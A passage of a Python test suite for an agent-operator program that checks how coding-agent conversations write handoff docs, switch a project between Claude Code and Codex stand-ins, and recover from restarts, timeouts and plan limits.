        doc = self.doc_of(handoffs, lane)
        doc.write_text(DOC)
        # the setting ended the conversation (moved_off) after its doc was kept and before it ended for it
        self.rewrite(lane, state="off", handoff={"stage": "written", "since": FIXED, "doc": str(doc), "tries": 1})
        again = self.generation(FAKE_ACP_HANDOFF="write", FAKE_ACP_HANDOFF_TEXT=DOC)
        again.table["other"] = dict(again.table["fake"])
        again._moved_on = lambda entry: True            # the setting asks for the other agent
        again.wanted = lambda setting=None: ("other", None)
        self.use(20000)
        card = self.next_card(again, lane, folder, "words for the other agent")
        self.assertEqual(self.reply_of(card), "ECHO: words for the other agent")
        self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, card, text=DOC)))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        self.assertEqual((self.entry(lane)["agent"], self.entry(lane)["past_sessions"]), ("other", ["fake-session-1"]))

    # -- the operator's own end
    def test_the_operators_end_in_the_handoff_turn_counts_no_try_and_the_handoff_goes_on_when_it_is_back(self):
        mine, lane, folder, handoffs = self.writes("end-writing", how="stall")
        before = self.posts()
        card = self.due_now(lane)
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 1, 20), mine.notes)
        mine.close_all()        # Quit, an update of the operator: its agents end with it
        self.assertEqual(mine.running(), [])
        # the turn the end cut short is rolled back with no try counted, and the agent has not failed
        self.assertTrue(until(lambda: (self.stage(lane), self.tries(lane)) == ("due", 0), 10),
                        (self.entry(lane), mine.notes))
        self.assertIsNone(self.entry(lane).get("failures"))
        self.assertEqual(self.posts(), {**before, card: 1})
        # the operator is back: the agent is brought back and the doc is written at once, with no card
        with mock.patch.object(lanes, "now", lambda: LATER):
            again = self.again(FAKE_ACP_HANDOFF="write")
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), again.notes))
        self.assertEqual((self.tries(lane), self.picked_up()), (1, [("resume", "fake-session-1")]))
        self.assertEqual(self.posts(), {**before, card: 1})

    # -- two lanes
    def test_two_lanes_due_at_once_each_write_their_doc_and_start_their_own_new_conversation(self):
        self.goes_ahead()
        self.use(1000)
        mine = self.generation(FAKE_ACP_HANDOFF="write", FAKE_ACP_HANDOFF_TEXT=DOC, FAKE_ACP_HANDOFF_SECONDS="2")
        mine.wait_seconds, mine.handoff_instructions = 2, str(self.skill)
        pair = []
        for name in ("pair-a", "pair-b"):
            lane, folder = self.lane(name)
            mine.start(lane, "fake", "", "haiku", str(folder), name)
            pair.append((lane, folder, self.handoffs_of(lane)))
        self.use(150000)
        with mock.patch.object(lanes, "now", lambda: LATER):
            cards = [self.say(lane, "Due", "words that make it due") for lane, _, _ in pair]
            for card in cards:
                self.assertEqual(self.reply_of(card), "ECHO: words that make it due")
            self.assertTrue(until(lambda: all(self.stage(lane) == "fresh due" for lane, _, _ in pair), 30), mine.notes)
        self.assertTrue(until(lambda: mine.running() == [], 15))
        self.assertEqual(len(self.handoff_prompts()), 2)
        for lane, folder, handoffs in pair:
            self.assertEqual(self.entry(lane)["handoff"]["doc"], str(self.doc_of(handoffs, lane)))
            self.assertEqual(self.doc_of(handoffs, lane).read_text(), DOC)
        self.use(20000)
        for lane, folder, handoffs in pair:
            card = self.next_card(mine, lane, folder, "words after the handoff")
            self.assertEqual(self.reply_of(card), "ECHO: words after the handoff")
            self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, card, text=DOC)))
        self.assertTrue(until(lambda: all(self.entry(lane)["fresh"] is None for lane, _, _ in pair), 10))
        sessions = sorted(self.entry(lane)["session"] for lane, _, _ in pair)
        self.assertEqual(sessions, ["fake-session-3", "fake-session-4"])

    # -- ran
    def test_a_conversation_that_ran_again_after_its_doc_and_took_a_card_writes_a_new_doc_and_ends_for_it(self):
        # it went on after its doc, since something of it ran when it was to end, and answered a card that doc cannot
        # hold: ending for that doc would leave the answer out of the new conversation, as for one picked up again
        mine, lane, folder, handoffs = self.writes("ran-again", "open", FAKE_ACP_BACKGROUND="1",
                                                   FAKE_ACP_HANDOFF_OPEN_ONCE="1")
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.due_now(lane)
            self.assertTrue(until(lambda: self.said(mine, "the conversation of lane %s did not end for its handoff "
                                                          "doc" % lane), 20), mine.notes)
        doc = self.doc_of(handoffs, lane)
        self.assertEqual(self.entry(lane)["handoff"], {"stage": "written", "since": LATER, "doc": str(doc), "tries": 1})
        self.assertEqual(mine.running(), [lane])
        self.assertEqual(self.logged("closed"), [])
        # it takes cards: the card is answered, the handoff is due again with its tries, and the open call's end is
        # the safe moment of a second doc, which the conversation ends for
        card = self.say(lane, "End", "end the call")
        self.assertEqual(self.reply_of(card), "ECHO: end the call")
        self.assertTrue(self.said(mine, "its conversation is at work again since its handoff doc was kept, which the "
                                        "doc does not hold"), mine.notes)
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 20), mine.notes)
        self.assertEqual(len(self.handoff_prompts()), 2)
        newer = self.entry(lane)["handoff"]["doc"]
        self.assertNotEqual(newer, str(doc))
        self.assertEqual((self.entry(lane)["fresh"]["doc"], self.entry(lane)["handoff"]["tries"]), (newer, 2))
        self.assertTrue(doc.exists())       # nothing is deleted
        self.assertEqual(self.logged("closed"), ["fake-session-1"])
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        self.use(20000)
        second = self.next_card(mine, lane, folder, "words after the handoff")
        self.assertEqual(self.reply_of(second), "ECHO: words after the handoff")
        self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, second, text=DOC)))

    # -- waits: a newer operator waits for the handoff turn as for a card's turn
    def in_the_handoff_turn(self, mine, lane):
        """The lane's handoff turn under way, the turn of the card that made it
        due ended: the record says the agent is in the middle of a turn, so a
        newer operator waits to replace this one (agent_operator.in_a_turn), and
        the operator is not quiet, so the app's update waits too."""
        self.due_now(lane)
        self.assertTrue(until(lambda: self.stage(lane) == "writing" and self.entry(lane)["working"] == [], 20),
                        (self.entry(lane), mine.notes))
        self.assertEqual(lanes.mid_turn(self.folder), [lane])
        self.assertEqual(agent_operator.in_a_turn({"home": str(self.folder), "mac": True}), [lane])
        self.assertFalse(mine.nothing_running())

    def test_a_newer_operator_waits_for_a_handoff_turn_whose_doc_is_kept(self):
        mine, lane, folder, handoffs = self.writes("waits-kept", "write", FAKE_ACP_HANDOFF_SECONDS="3")
        self.in_the_handoff_turn(mine, lane)
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 20), mine.notes)
        self.assertEqual(lanes.mid_turn(self.folder), [])

    def test_a_newer_operator_waits_for_a_handoff_turn_whose_doc_is_refused(self):
        mine, lane, folder, handoffs = self.writes("waits-refused", "empty", FAKE_ACP_HANDOFF_SECONDS="3")
        self.in_the_handoff_turn(mine, lane)
        self.assertTrue(until(lambda: (self.stage(lane), self.tries(lane)) == ("due", 1), 20), mine.notes)
        self.assertEqual((self.entry(lane)["state"], mine.running()), ("running", [lane]))
        self.assertEqual(lanes.mid_turn(self.folder), [])

    def test_a_newer_operator_waits_for_a_handoff_turn_until_its_time_limit_stops_it(self):
        patch = mock.patch.object(lanes, "HANDOFF_TURN_SECONDS", 3)
        patch.start()
        self.addCleanup(patch.stop)
        mine, lane, folder, handoffs = self.writes("waits-late", "late")
        self.in_the_handoff_turn(mine, lane)
        self.assertTrue(until(lambda: self.said(mine, "the handoff of lane %s did not go ahead (its turn did not end "
                                                      "within 3 seconds, so it was stopped)" % lane), 20), mine.notes)
        self.assertEqual((self.entry(lane)["state"], mine.running()), ("running", [lane]))
        self.assertEqual(lanes.mid_turn(self.folder), [])

    def test_a_newer_operator_waits_for_a_handoff_turn_until_its_program_ends(self):
        mine, lane, folder, handoffs = self.writes("waits-crash", "crash", FAKE_ACP_HANDOFF_SECONDS="3")
        self.in_the_handoff_turn(mine, lane)
        self.assertTrue(until(lambda: (self.entry(lane)["state"], self.stage(lane)) == ("failed", "due"), 30),
                        (self.entry(lane), mine.notes))
        self.assertEqual(lanes.mid_turn(self.folder), [])

    def test_a_newer_operator_waits_for_a_handoff_turn_until_the_operator_ends(self):
        mine, lane, folder, handoffs = self.writes("waits-end", "stall")
        self.in_the_handoff_turn(mine, lane)
        mine.close_all()
        # the record is left saying running, as any end of the operator leaves it, and the turn rolled back
        self.assertTrue(until(lambda: (self.entry(lane)["state"], self.stage(lane), self.tries(lane))
                              == ("running", "due", 0), 10), (self.entry(lane), mine.notes))
        self.assertEqual(lanes.mid_turn(self.folder), [])

    # -- the switch doc: the setting moves the project to the other agent, and the old agent writes the doc
    OLD_NAMES = {"claude": "haiku-default-irm-06-1", "codex": "gpt-6-astra-xhigh-irm-06-1"}        # each stand-in's code name on Nov 6
    ASKS = {"claude": "gpt-6-astra", "codex": ""}       # the setting that moves the project away from each: Codex's
    #                                                     model, and Default, which is Claude Code
    LABELS = {"claude": "Codex", "codex": "Claude Code"}        # the agent the work moves to
    SESSIONS = {"claude": "fake-session-1", "codex": "fake-codex-1"}        # each stand-in's first conversation

    def duo_lanes(self, claude=None, codex=None, limits=None):
        """A Lanes whose table holds the Claude Code stand-in as "claude" and the Codex stand-in as "codex" (the
        operator's own entries, the stand-ins as their programs), so the setting (follow) moves a project between
        them; each answers its handoff turn by writing the doc, unless claude or codex say another way."""
        known = lanes.agents.KNOWN["codex"]
        entry = {k: v for k, v in known.items() if k not in ("node", "package", "codex_native", "codex_package",
                                                              "program")}
        # each session/new of the Codex stand-in gets its own id, so a separate agent's session and the new
        # conversation on Codex are told apart
        entry.update(program=sys.executable, args=[CODEX],
                     env={**known["env"], **self.env, "FAKE_CODEX_HANDOFF": "write", "FAKE_CODEX_HANDOFF_TEXT": DOC,
                          "FAKE_CODEX_SESSIONS": str(self.codex_sessions), **(codex or {})})
        table = {"claude": {"label": "Claude Code", "program": sys.executable, "args": [FAKE], "limit_error": "claude",
                            "plan": "Claude", "env": {**self.env, "FAKE_ACP_HANDOFF": "write",
                                                      "FAKE_ACP_HANDOFF_TEXT": DOC, **(claude or {})}},
                 "codex": entry}
        notes = []
        mine = lanes.Lanes(self.folder, self.board.base, self.board.key_file, table=table, home=str(self.allowed),
                           note=notes.append, session_meta={"marker": "meta"},
                           limits_file=str(limits) if limits else None)
        mine.notes, mine.wait_seconds, mine.handoff_instructions = notes, 2, str(self.skill)
        mine.handoff_percent = agent_names.HANDOFF_DEFAULT      # the board's threshold has come: none saved
        self.addCleanup(mine.close_all)
        return mine

    def duo(self, name, old="claude", card=True, **more):
        """A running lane on the stand-in of one agent (old: claude or codex), its handoff able to go ahead, that
        has answered a card and is idle (card False: it was never handed one)."""
        self.goes_ahead()
        self.use(1000)
        lane, folder = self.lane(name)
        mine = self.duo_lanes(**more)
        if old == "codex":
            mine.follow(self.ASKS["claude"])        # Codex runs under the setting that picks it
        with mock.patch.object(lanes, "now", lambda: FIXED):
            mine.start(lane, old, "", "haiku" if old == "claude" else "", str(folder), name)
        if card:
            first = self.say(lane, "First", "words of the first card")
            self.assertEqual(self.reply_of(first), "ECHO: words of the first card")
            self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
            self.assertTrue(until(lambda: not self.board.holds_claim(lane), 10))
        self.assertEqual(self.entry(lane)["name"], self.OLD_NAMES[old])
        return mine, lane, folder, self.handoffs_of(lane)

    def switch_runs(self, old):
        mine, lane, folder, handoffs = self.duo("switch-" + old, old)
        new, name = {"claude": "codex", "codex": "claude"}[old], self.OLD_NAMES[old]
        before = self.posts()
        with mock.patch.object(lanes, "now", lambda: LATER):
            mine.follow(self.ASKS[old])
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes))
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        # the old conversation wrote the doc at its first quiet moment, in one turn of the operator's own that
        # says which agent the work moves to, and the conversation ended for it
        doc = self.doc_of(handoffs, lane, name)
        self.assertEqual(self.entry(lane)["handoff"], {"stage": "fresh due", "since": LATER, "doc": str(doc),
                                                       "tries": 1})
        self.assertEqual(doc.read_text(), DOC)
        self.assertEqual(stat.S_IMODE(doc.stat().st_mode), 0o600)
        self.assertEqual(self.moc(lane), ["- [[%s]]" % doc.stem])
        day = time.strftime("%Y%m%d", time.localtime(LATER))
        asked = self.handoff_prompts()
        none = (str(handoffs / lanes.LESSONS), None, 0)         # no lessons file yet: the request says so
        self.assertEqual(asked, [lanes.cards.switch_text(self.LABELS[old], str(self.skill), str(doc), day, name=name,
                                                         lessons=none)])
        self.assertIn("The person switched this project's agent to %s in Facilitator's Settings"
                      % self.LABELS[old], asked[0])
        self.assertEqual((self.entry(lane)["state"], self.entry(lane)["session"]), ("off", self.SESSIONS[old]))
        self.assertEqual(self.posts(), before)          # nothing of it is posted on any card
        # the lane's next card starts the other agent, from the doc, and the old conversation is a past one
        self.use(20000)
        card = self.next_card(mine, lane, folder, "words for the other agent")
        self.assertEqual(self.reply_of(card), "ECHO: words for the other agent")
        first = self.prompts_seen()[-1]
        self.assertTrue(first.startswith(self.first_prompt(lane, folder, card, text=DOC, previous=name)), first)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == self.SESSIONS[new], 10), self.entry(lane))
        done = self.entry(lane)
        self.assertEqual((done["agent"], done["past_sessions"], done["handoff"], done["fresh"]),
                         (new, [self.SESSIONS[old]], None, None))
        self.assertEqual(self.posts(), {**before, card: 1})

    def test_a_running_claude_code_switched_to_codex_writes_the_doc_at_its_first_quiet_moment_and_codex_starts_from_it(self):
        self.switch_runs("claude")

    def test_a_running_codex_switched_to_claude_code_writes_the_doc_at_its_first_quiet_moment_and_claude_code_starts_from_it(self):
        self.switch_runs("codex")

    def test_a_card_that_waits_while_the_old_agent_writes_the_switch_doc_is_answered_once_by_the_other_agent(self):
        mine, lane, folder, handoffs = self.duo("switch-card", claude={"FAKE_ACP_HANDOFF_SECONDS": "3"})
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 1, 20), mine.notes)
        waiting = self.say(lane, "Meanwhile", "words that came during the switch doc")
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), mine.notes)
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        self.assertFalse(self.board.card(waiting).get("reply"))
        self.assertEqual(sum("words that came during the switch doc" in p for p in self.prompts_seen()), 0)
        self.use(20000)
        self.wants(mine, lane, folder)
        self.assertEqual(self.reply_of(waiting), "ECHO: words that came during the switch doc")
        first = self.prompts_seen()[-1]
        self.assertTrue(first.startswith(self.first_prompt(lane, folder, waiting, "Meanwhile", DOC)), first)
        time.sleep(2)
        self.assertEqual(self.posts()[waiting], 1)      # answered once, by the other agent
        self.assertEqual(sum("words that came during the switch doc" in p for p in self.prompts_seen()), 1)

    def test_an_off_conversation_is_picked_up_on_its_own_agent_to_write_the_doc_before_any_card(self):
        mine, lane, folder, handoffs = self.duo("switch-off", "codex")
        self.move(34)
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        self.assertEqual(self.entry(lane)["state"], "off")
        mine.follow(self.ASKS["codex"])         # the setting asks for Claude Code while Codex is off
        self.use(20000)
        card = self.say(lane, "Second", "words after the quiet")
        self.wants(mine, lane, folder)          # the lane's start picks the old conversation up first
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes))
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        self.assertEqual(self.picked_up(), [("resume", "fake-codex-1")])
        asked = self.handoff_prompts()
        self.assertEqual(len(asked), 1)
        self.assertIn("The person switched this project's agent to Claude Code in Facilitator's Settings", asked[0])
        self.assertEqual(sum("words after the quiet" in p for p in self.prompts_seen()), 0)    # no card was handed over
        self.assertFalse(self.board.card(card).get("reply"))
        doc = Path(self.entry(lane)["handoff"]["doc"])
        self.assertEqual(doc.read_text(), DOC)
        # the next start of the lane is the other agent's, from the doc, and it answers the card once
        self.wants(mine, lane, folder)
        self.assertEqual(self.reply_of(card), "ECHO: words after the quiet")
        first = self.prompts_seen()[-1]
        self.assertTrue(first.startswith(self.first_prompt(lane, folder, card, text=DOC, previous="gpt-6-astra-xhigh-irm-06-1")), first)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-1", 10), self.entry(lane))
        self.assertEqual((self.entry(lane)["agent"], self.entry(lane)["past_sessions"]), ("claude", ["fake-codex-1"]))
        time.sleep(2)
        self.assertEqual(self.posts()[card], 1)

    def test_with_a_worker_running_the_switch_doc_waits_for_it(self):
        mine, lane, folder, handoffs = self.duo("switch-worker", claude={
            "FAKE_ACP_HOLD": "1", "FAKE_ACP_BOARD": self.board.base, "FAKE_ACP_KEY_FILE": str(self.board.key_file)})
        held = self.say(lane, "Long job", "please start a worker for me")
        self.assertEqual(self.reply_of(held), "Dispatched. The worker is running.")
        self.assertTrue(until(lambda: not self.board.holds_claim(lane), 10))
        mine.follow(self.ASKS["claude"])
        time.sleep(2.5)
        self.assertEqual((self.handoff_prompts(), mine.running()), ([], [lane]))      # the turn held for the worker is open
        card = self.say(lane, "Short one", "a plain question")
        self.assertEqual(self.reply_of(card), "ECHO: a plain question")       # handed over before the switch
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes))
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)

    def test_switching_back_before_the_quiet_moment_writes_nothing(self):
        mine, lane, folder, handoffs = self.duo("switch-back", claude={
            "FAKE_ACP_HOLD": "1", "FAKE_ACP_BOARD": self.board.base, "FAKE_ACP_KEY_FILE": str(self.board.key_file)})
        held = self.say(lane, "Long job", "please start a worker for me")
        self.assertEqual(self.reply_of(held), "Dispatched. The worker is running.")
        self.assertTrue(until(lambda: not self.board.holds_claim(lane), 10))
        mine.follow(self.ASKS["claude"])
        mine.follow(self.ASKS["codex"])             # back to Default, which is the agent it runs on
        card = self.say(lane, "Short one", "a plain question")
        self.assertEqual(self.reply_of(card), "ECHO: a plain question")
        time.sleep(2.5)
        self.assertEqual((self.handoff_prompts(), mine.running()), ([], [lane]))
        self.assertEqual((self.entry(lane)["state"], self.entry(lane).get("handoff")), ("running", None))
        self.assertEqual(list(handoffs.glob("handoff-*")), [])

    def test_a_setting_that_goes_back_while_the_switch_doc_is_written_leaves_the_conversation_going_on(self):
        mine, lane, folder, handoffs = self.duo("switch-back-during", claude={"FAKE_ACP_HANDOFF_SECONDS": "3"})
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 1, 20), mine.notes)
        mine.follow(self.ASKS["codex"])             # back, while the turn is under way
        self.assertTrue(until(lambda: self.said(mine, "the switch doc of lane %s is not used" % lane), 30), mine.notes)
        self.assertEqual((self.entry(lane)["state"], self.entry(lane)["handoff"], mine.running()),
                         ("running", None, [lane]))
        self.assertEqual(len(list(handoffs.glob("handoff-*"))), 1)      # the doc stays in the folder, unused
        card = self.say(lane, "Next", "words after the switch back")
        self.assertEqual(self.reply_of(card), "ECHO: words after the switch back")
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])

    def test_a_kept_switch_doc_is_cleared_when_the_setting_goes_back_before_the_conversation_ended_for_it(self):
        mine, lane, folder, handoffs = self.duo("switch-clear")
        doc = handoffs / "handoff-kept-by-hand.md"
        doc.write_text(DOC)
        mine.record.update(lane, handoff={"stage": "written", "since": FIXED, "doc": str(doc), "tries": 1,
                                          "switch": "codex"})
        mine.follow(self.ASKS["codex"])             # the setting asks for the agent it runs on: not Codex
        self.assertTrue(until(lambda: self.entry(lane)["handoff"] is None, 20), (self.entry(lane), mine.notes))
        self.assertTrue(self.said(mine, "the switch doc of lane %s is not used" % lane), mine.notes)
        self.assertEqual((self.entry(lane)["state"], mine.running()), ("running", [lane]))
        self.assertTrue(doc.exists())               # the doc stays in the folder
        card = self.say(lane, "Next", "words after the switch back")
        self.assertEqual(self.reply_of(card), "ECHO: words after the switch back")
        self.assertEqual(self.handoff_prompts(), [])

    # -- plain: what is switched as before, with no doc
    def test_a_conversation_that_never_got_its_first_card_is_switched_with_no_doc(self):
        mine, lane, folder, handoffs = self.duo("switch-new", card=False)
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: mine.running() == [], 20), mine.notes)
        self.assertEqual((self.entry(lane)["state"], self.entry(lane).get("no_doc_for")), ("off", None))
        self.assertEqual(self.handoff_prompts(), [])
        card = self.next_card(mine, lane, folder, "words for the other agent")
        self.assertEqual(self.reply_of(card), "ECHO: words for the other agent")
        self.assertEqual(self.entry(lane)["agent"], "codex")
        self.assertNotIn(PREVIOUS_WORDS, self.prompts_seen()[-1])

    def test_a_switch_is_made_as_before_while_no_handoff_goes_ahead(self):
        mine, lane, folder, handoffs = self.duo("switch-ahead-off")
        patch = mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", False)       # guard: nothing changes
        patch.start()
        self.addCleanup(patch.stop)
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: mine.running() == [], 20), mine.notes)
        self.assertEqual(self.handoff_prompts(), [])
        self.assertEqual((self.entry(lane)["state"], self.entry(lane).get("handoff")), ("off", None))
        card = self.next_card(mine, lane, folder, "words for the other agent")
        self.assertEqual(self.reply_of(card), "ECHO: words for the other agent")
        self.assertEqual(self.entry(lane)["agent"], "codex")
        self.assertNotIn(PREVIOUS_WORDS, self.prompts_seen()[-1])

    # -- the plan's marks
    def test_a_switch_doc_goes_ahead_at_99_percent_of_the_plan_where_a_threshold_doc_does_not(self):
        limits = self.root / "switch-limits.json"
        limits.write_text(json.dumps({"five_hour": {"used_percentage": 99, "resets_at": time.time() + 3600}}))
        mine, lane, folder, handoffs = self.duo("switch-limit", limits=limits)
        # guard: a threshold doc still does not start at that mark
        self.due_now(lane)
        self.assertTrue(until(lambda: self.said(mine, "did not start: the Claude plan's five-hour limit is at 99%"),
                              20), mine.notes)
        self.assertEqual(self.handoff_prompts(), [])
        # the switch doc does, and is kept, though the turn is under way at that mark
        with mock.patch.object(lanes, "now", lambda: LATER):
            mine.follow(self.ASKS["claude"])
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes))
        asked = self.handoff_prompts()
        self.assertEqual(len(asked), 1)
        self.assertIn("switched this project's agent to Codex", asked[0])
        self.assertEqual(self.doc_of(handoffs, lane).read_text(), DOC)
        self.assertEqual(self.said(mine, "so its turn was stopped"), 0)

    # -- restart
    def test_an_operator_that_ends_in_the_switch_doc_turn_puts_the_handoff_back_and_the_next_start_writes_it_again(self):
        mine, lane, folder, handoffs = self.duo("switch-restart", claude={"FAKE_ACP_HANDOFF": "stall"})
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: self.stage(lane) == "writing", 20), (self.entry(lane), mine.notes))
        marks = self.entry(lane)["handoff"]
        self.assertEqual((marks["switch"], marks["before"], marks["tries"]), ("codex", None, 1))
        self.assertTrue(marks["doc"].startswith(str(handoffs) + "/handoff-"))
        # the record says the agent is in the middle of a turn, so a newer operator waits, and it is not quiet
        self.assertEqual(lanes.mid_turn(self.folder), [lane])
        self.assertFalse(mine.nothing_running())
        mine.close_all()
        self.assertTrue(until(lambda: self.entry(lane)["handoff"] is None, 10), (self.entry(lane), mine.notes))
        self.assertEqual(lanes.mid_turn(self.folder), [])
        self.assertEqual((self.entry(lane)["state"], self.entry(lane).get("no_doc_for")), ("running", None))
        # an operator killed in the same turn leaves the record saying writing: the next one puts it back at the
        # conversation's next start, and the conversation writes the switch doc again
        self.rewrite(lane, handoff=marks)
        self.assertEqual(lanes.mid_turn(self.folder), [lane])
        again = self.duo_lanes()
        again.follow(self.ASKS["claude"])
        again.reload()
        self.assertEqual(self.entry(lane)["state"], "off")      # nothing was open in it, so it starts on its next card
        self.use(20000)
        card = self.next_card(again, lane, folder, "words after the restart")
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 40), (self.entry(lane), again.notes))
        self.assertTrue(self.said(again, "the switch doc of lane %s was not written (the operator or the app ended "
                                         "during its turn, which was lost); the handoff is back as it was" % lane),
                        again.notes)
        self.assertEqual(len(self.handoff_prompts()), 2)
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        self.assertTrue(until(lambda: again.running() == [], 15), again.notes)
        self.wants(again, lane, folder)
        self.assertEqual(self.reply_of(card), "ECHO: words after the restart")
        self.assertEqual(self.entry(lane)["agent"], "codex")

    # -- failed: the old agent cannot write it
    def failed_switch(self, name, old="claude", claude=None, codex=None, **more):
        """The old agent cannot write the doc: it is ended, the record names the setting it could not switch for,
        the handoff is as it was, and no doc is kept. The lane's next card starts the other agent at once with no
        doc, and the old conversation is not picked up again. The Lanes and the lane's folder."""
        mine, lane, folder, handoffs = self.duo(name, old, claude=claude, codex=codex, **more)
        new, setting = {"claude": "codex", "codex": "claude"}[old], self.ASKS[old]
        mine.follow(setting)
        self.assertTrue(until(lambda: mine.running() == [], 30), (self.entry(lane), mine.notes))
        kept = self.entry(lane)
        self.assertEqual((kept["state"], kept["no_doc_for"], kept["handoff"], kept.get("fresh")),
                         ("off", setting, None, None))
        self.assertEqual(list(handoffs.glob("handoff-*")), [])
        self.assertTrue(self.said(mine, "the other agent starts with no doc"), mine.notes)
        # the next card starts the other agent right away, from no doc; the old conversation stays a past one
        self.use(20000)
        card = self.next_card(mine, lane, folder, "words for the other agent")
        # its first reply ends with one plain line saying why there was no doc, the reason the log gave
        self.assertTrue(kept["no_doc_why"])
        self.assertEqual(self.reply_of(card),
                         "ECHO: words for the other agent\n\n" + lanes.cards.no_doc_line(kept["no_doc_why"]))
        first = self.prompts_seen()[-1]
        self.assertNotIn(PREVIOUS_WORDS, first)
        told = self.told_of(lane)
        self.assertTrue(first.startswith(fake_intro(folder.name, lane, told)), first)
        self.assertEqual(self.picked_up(), [])      # the old conversation was not picked up again
        self.assertTrue(until(lambda: self.entry(lane)["session"] == self.SESSIONS[new], 10), self.entry(lane))
        done = self.entry(lane)
        self.assertEqual((done["agent"], done["past_sessions"], done.get("no_doc_for"), done.get("no_doc_why")),
                         (new, [self.SESSIONS[old]], None, None))     # a new conversation's record has no such field
        self.assertEqual(self.posts()[card], 1)
        # once: the next reply of the new conversation carries no such line
        again = self.say(lane, "Third", "words after the first reply")
        self.assertEqual(self.reply_of(again), "ECHO: words after the first reply")
        return mine, lane

    def test_an_old_agent_that_writes_no_file_is_ended_and_the_other_agent_starts_with_no_doc(self):
        mine, lane = self.failed_switch("switch-none", claude={"FAKE_ACP_HANDOFF": "none"})
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertTrue(self.said(mine, "the switch doc of lane %s was not written (no file was written at the path "
                                        "its turn named); the handoff is back as it was" % lane), mine.notes)

    def test_a_codex_that_writes_no_file_is_ended_and_claude_code_starts_with_no_doc(self):
        mine, lane = self.failed_switch("switch-none-codex", "codex", codex={"FAKE_CODEX_HANDOFF": "none"})
        self.assertEqual(len(self.handoff_prompts()), 1)

    def test_an_old_agent_with_no_handoff_instructions_is_switched_with_no_turn_and_no_doc(self):
        mine, lane, folder, handoffs = self.duo("switch-no-skill")
        mine.handoff_instructions = str(self.root / "no-such-file" / "handoff-instructions.md")
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: mine.running() == [], 30), (self.entry(lane), mine.notes))
        self.assertEqual(self.handoff_prompts(), [])
        self.assertEqual((self.entry(lane)["state"], self.entry(lane)["no_doc_for"], self.entry(lane).get("handoff")),
                         ("off", self.ASKS["claude"], None))
        self.assertTrue(self.said(mine, "the switch doc of lane %s was not written (Facilitator's handoff instructions "
                                        "are missing)" % lane), mine.notes)
        card = self.next_card(mine, lane, folder, "words for the other agent")
        # nothing on the screen said so before: the other agent's first reply ends with one plain line saying why
        self.assertEqual(self.reply_of(card), "ECHO: words for the other agent\n\n" + lanes.cards.no_doc_line(
            "Facilitator's handoff instructions are missing"))
        self.assertEqual(self.entry(lane)["agent"], "codex")
        self.assertEqual(self.picked_up(), [])

    # -- Facilitator's own handoff instructions: the turn names the file the operator ships, never a skill
    def home_with_skills(self):
        """A home folder that holds a handoff skill of the person's for each agent, which the turn never reads."""
        home = tempfile.mkdtemp(prefix="home-", dir=str(self.root))
        for where in (".claude", ".agents"):
            skill = Path(home, where, "skills", "handoff", "SKILL.md")
            skill.parent.mkdir(parents=True)
            skill.write_text("A handoff skill of the person's own.\n")
        return home

    def names_the_shipped_file(self, prompt, home):
        shipped = str(lanes.HERE / "handoff-instructions.md")
        self.assertIn("Follow Facilitator's handoff instructions, which are in the file %s, to write the doc" % shipped,
                      prompt)
        for other in ("skill named handoff", "SKILL.md", home, "handoff skill"):
            self.assertNotIn(other, prompt)

    def test_a_threshold_handoff_turn_names_the_shipped_file_when_the_home_folder_holds_a_skill_of_its_own(self):
        mine, lane, folder, handoffs = self.writes("shipped-threshold")
        mine.handoff_instructions = None        # no file of a test's: the operator's own, which ships with it
        home = self.home_with_skills()
        with mock.patch.dict(os.environ, {"HOME": home}), mock.patch.object(lanes, "now", lambda: LATER):
            self.due_now(lane)
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 20), (self.entry(lane), mine.notes))
        asked = self.handoff_prompts()
        self.assertEqual(len(asked), 1)
        self.names_the_shipped_file(asked[0], home)
        self.assertEqual(self.doc_of(handoffs, lane).read_text(), DOC)

    def shipped_switch(self, old):
        mine, lane, folder, handoffs = self.duo("shipped-" + old, old)
        mine.handoff_instructions = None
        home = self.home_with_skills()
        with mock.patch.dict(os.environ, {"HOME": home}), mock.patch.object(lanes, "now", lambda: LATER):
            mine.follow(self.ASKS[old])
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes))
        asked = self.handoff_prompts()
